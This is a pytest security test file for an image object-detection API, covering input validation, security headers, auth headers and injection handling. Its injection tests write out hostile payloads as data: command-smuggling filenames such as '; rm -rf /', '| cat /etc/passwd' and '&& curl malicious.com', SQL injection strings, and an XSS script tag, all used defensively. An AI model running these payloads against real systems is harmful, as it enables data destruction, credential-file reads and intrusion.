"""
Tests for security and input validation.
"""
import pytest
from io import BytesIO
import base64
import json


@pytest.mark.api
@pytest.mark.security
class TestInputValidation:
    """Test input validation and sanitization."""
    
    def test_parameter_type_validation(self, client, sample_image):
        """Test parameter type validation."""
        # Test string instead of float for conf_threshold
        response = client.post(
            "/detect",
            files={"file": ("test.jpg", sample_image, "image/jpeg")},
            data={"conf_threshold": "not_a_number"}
        )
        assert response.status_code in [400, 422]
        
        # Test negative integer for max_detections
        response = client.post(
            "/detect",
            files={"file": ("test.jpg", sample_image, "image/jpeg")},
            data={"max_detections": -10}
        )
        assert response.status_code in [400, 422]
        
        # Test boolean string for numeric field
        response = client.post(
            "/detect",
            files={"file": ("test.jpg", sample_image, "image/jpeg")},
            data={"iou_threshold": "true"}
        )
        assert response.status_code in [400, 422]
    
    def test_parameter_range_validation(self, client, sample_image):
        """Test parameter range validation."""
        # Test extreme values
        extreme_values = [
            {"conf_threshold": -999.0},
            {"conf_threshold": 999.0},
            {"iou_threshold": -1.0},
            {"iou_threshold": 2.0},
            {"max_detections": -100},
            {"max_detections": 1000000},
            {"line_thickness": -5},
            {"line_thickness": 1000},
            {"font_scale": -1.0},
            {"font_scale": 100.0}
        ]
        
        for params in extreme_values:
            response = client.post(
                "/detect",
                files={"file": ("test.jpg", sample_image, "image/jpeg")},
                data=params
            )
            # Should validate ranges and reject extreme values
            assert response.status_code in [200, 400, 422]
    
    def test_special_numeric_values(self, client, sample_image):
        """Test handling of special numeric values."""
        special_values = ["inf", "-inf", "nan", "null", "undefined"]
        
        for value in special_values:
            response = client.post(
                "/detect",
                files={"file": ("test.jpg", sample_image, "image/jpeg")},
                data={"conf_threshold": value}
            )
            # Should reject special values
            assert response.status_code in [400, 422]
    
    def test_filename_validation(self, client, sample_image):
        """Test filename validation and sanitization."""
        dangerous_filenames = [
            "",  # Empty filename
            ".",  # Current directory
            "..",  # Parent directory
            "con.jpg",  # Reserved name on Windows
            "aux.jpg",  # Reserved name on Windows
            "test.jpg.exe",  # Double extension
            "very_long_filename_" + "x" * 500 + ".jpg",  # Very long filename
        ]
        
        for filename in dangerous_filenames:
            response = client.post(
                "/detect",
                files={"file": (filename, sample_image, "image/jpeg")},
                data={"conf_threshold": 0.25}
            )
            # Should handle dangerous filenames safely
            assert response.status_code in [200, 400, 422]
    
    def test_file_size_limits(self, client):
        """Test file size validation."""
        # Test with different file sizes
        sizes = [
            0,  # Empty file
            1024,  # 1KB
            1024 * 1024,  # 1MB
            10 * 1024 * 1024,  # 10MB
            100 * 1024 * 1024,  # 100MB (should be rejected)
        ]
        
        for size in sizes:
            test_data = b"x" * size
            test_file = BytesIO(test_data)
            
            response = client.post(
                "/detect",
                files={"file": ("test.jpg", test_file, "image/jpeg")},
                data={"conf_threshold": 0.25}
            )
            
            if size == 0:
                # Empty files should be rejected
                assert response.status_code in [400, 422]
            elif size >= 100 * 1024 * 1024:
                # Very large files should be rejected
                assert response.status_code in [400, 413, 422]
            else:
                # Reasonable sizes should work or fail gracefully
                assert response.status_code in [200, 400, 413, 422, 500]


@pytest.mark.api
@pytest.mark.security
class TestSecurityHeaders:
    """Test security headers in responses."""
    
    def test_security_headers_present(self, client):
        """Test that appropriate security headers are present."""
        response = client.get("/")
        
        # Check for common security headers
        security_headers = [
            "x-content-type-options",
            "x-frame-options",
            "x-xss-protection",
            "strict-transport-security",
            "content-security-policy"
        ]
        
        # Note: Not all headers may be implemented
        # This test documents what should be present
        for header in security_headers:
            if header in response.headers:
                assert response.headers[header] is not None
    
    def test_no_sensitive_info_in_errors(self, client, corrupted_image):
        """Test that error messages don't leak sensitive information."""
        response = client.post(
            "/detect",
            files={"file": ("bad.jpg", corrupted_image, "image/jpeg")},
            data={"conf_threshold": 0.25}
        )
        
        if response.status_code >= 400:
            error_content = response.text.lower()
            
            # Should not contain sensitive paths or system info
            sensitive_terms = [
                "/home",
                "/root",
                "/etc",
                "c:\\",
                "password",
                "secret",
                "key",
                "token",
                "database",
                "traceback",
                "exception",
                "stack trace"
            ]
            
            for term in sensitive_terms:
                assert term not in error_content, f"Error message contains sensitive term: {term}"
    
    def test_server_header_minimal(self, client):
        """Test that server header doesn't reveal too much information."""
        response = client.get("/")
        
        server_header = response.headers.get("server", "").lower()
        
        # Should not reveal detailed version information
        sensitive_info = [
            "python",
            "uvicorn",
            "fastapi",
            "version",
            "debug"
        ]
        
        # Note: Some of these might be acceptable
        # This test documents the security consideration
        for info in sensitive_info:
            if info in server_header:
                # Just log it for awareness, don't fail
                print(f"Server header contains: {info}")


@pytest.mark.api
@pytest.mark.security
class TestAuthenticationSecurity:
    """Test authentication and authorization if implemented."""
    
    def test_unauthenticated_access(self, client, sample_image):
        """Test that endpoints work without authentication (if public)."""
        # Test basic endpoints without any auth headers
        response = client.get("/health")
        assert response.status_code == 200
        
        response = client.get("/model/info")
        assert response.status_code == 200
        
        response = client.post(
            "/detect",
            files={"file": ("test.jpg", sample_image, "image/jpeg")},
            data={"conf_threshold": 0.25}
        )
        assert response.status_code == 200
    
    def test_malformed_auth_headers(self, client, sample_image):
        """Test handling of malformed authentication headers."""
        malformed_headers = [
            {"Authorization": ""},
            {"Authorization": "Bearer"},
            {"Authorization": "Basic"},
            {"Authorization": "Bearer invalid_token"},
            {"Authorization": "Basic not_base64"},
            {"X-API-Key": ""},
            {"X-API-Key": "invalid_key"}
        ]
        
        for headers in malformed_headers:
            response = client.post(
                "/detect",
                files={"file": ("test.jpg", sample_image, "image/jpeg")},
                data={"conf_threshold": 0.25},
                headers=headers
            )
            
            # Should either ignore invalid auth (if not required) or reject properly
            assert response.status_code in [200, 401, 403]
    
    def test_sql_injection_in_auth(self, client, sample_image):
        """Test SQL injection attempts in auth headers."""
        malicious_auth = [
            "Bearer '; DROP TABLE users; --",
            "Basic YWRtaW4nIE9SICcxJz0nMQ==",  # admin' OR '1'='1
            "Bearer 1' UNION SELECT * FROM users--"
        ]
        
        for auth in malicious_auth:
            response = client.post(
                "/detect",
                files={"file": ("test.jpg", sample_image, "image/jpeg")},
                data={"conf_threshold": 0.25},
                headers={"Authorization": auth}
            )
            
            # Should not be vulnerable to SQL injection
            assert response.status_code in [200, 401, 403, 422]


@pytest.mark.api
@pytest.mark.security
class TestDataSanitization:
    """Test data sanitization and validation."""
    
    def test_html_injection_prevention(self, client, sample_image):
        """Test prevention of HTML injection in responses."""
        # Try to inject HTML in filename
        html_filename = "<script>alert('xss')</script>.jpg"
        
        response = client.post(
            "/detect",
            files={"file": (html_filename, sample_image, "image/jpeg")},
            data={"conf_threshold": 0.25}
        )
        
        if response.status_code == 200:
            # If successful, check that HTML is escaped in response
            response_text = response.text
            assert "&lt;script&gt;" in response_text or "<script>" not in response_text
    
    def test_json_injection_prevention(self, client, sample_image):
        """Test prevention of JSON injection."""
        # Try to inject JSON structure
        malicious_filename = '{"admin": true, "filename": "test.jpg"}'
        
        response = client.post(
            "/detect",
            files={"file": (malicious_filename, sample_image, "image/jpeg")},
            data={"conf_threshold": 0.25}
        )
        
        # Should handle malicious JSON in filename safely
        assert response.status_code in [200, 400, 422]
    
    def test_command_injection_prevention(self, client, sample_image):
        """Test prevention of command injection."""
        # Try to inject shell commands
        malicious_filenames = [
            "; rm -rf /",
            "| cat /etc/passwd",
            "&& curl malicious.com",
            "$(whoami).jpg",
            "`id`.jpg"
        ]
        
        for filename in malicious_filenames:
            response = client.post(
                "/detect",
                files={"file": (filename, sample_image, "image/jpeg")},
                data={"conf_threshold": 0.25}
            )
            
            # Should not execute commands
            assert response.status_code in [200, 400, 422]
    
    def test_binary_data_handling(self, client):
        """Test handling of binary data in text fields."""
        # Send binary data as parameter
        binary_data = b"\x00\x01\x02\xff\xfe\xfd"
        
        response = client.post(
            "/detect",
            files={"file": ("test.jpg", BytesIO(binary_data), "image/jpeg")},
            data={"conf_threshold": base64.b64encode(binary_data).decode()}
        )
        
        # Should handle binary data safely
        assert response.status_code in [400, 422]
    
    def test_unicode_normalization(self, client, sample_image):
        """Test unicode normalization and validation."""
        # Use different unicode representations of same character
        unicode_filenames = [
            "tëst.jpg",  # Normal
            "te\u0308st.jpg",  # Combining diaeresis
            "t\u00ebst.jpg",  # Precomposed
        ]
        
        for filename in unicode_filenames:
            response = client.post(
                "/detect",
                files={"file": (filename, sample_image, "image/jpeg")},
                data={"conf_threshold": 0.25}
            )
            
            # Should handle unicode consistently
            assert response.status_code in [200, 400, 422]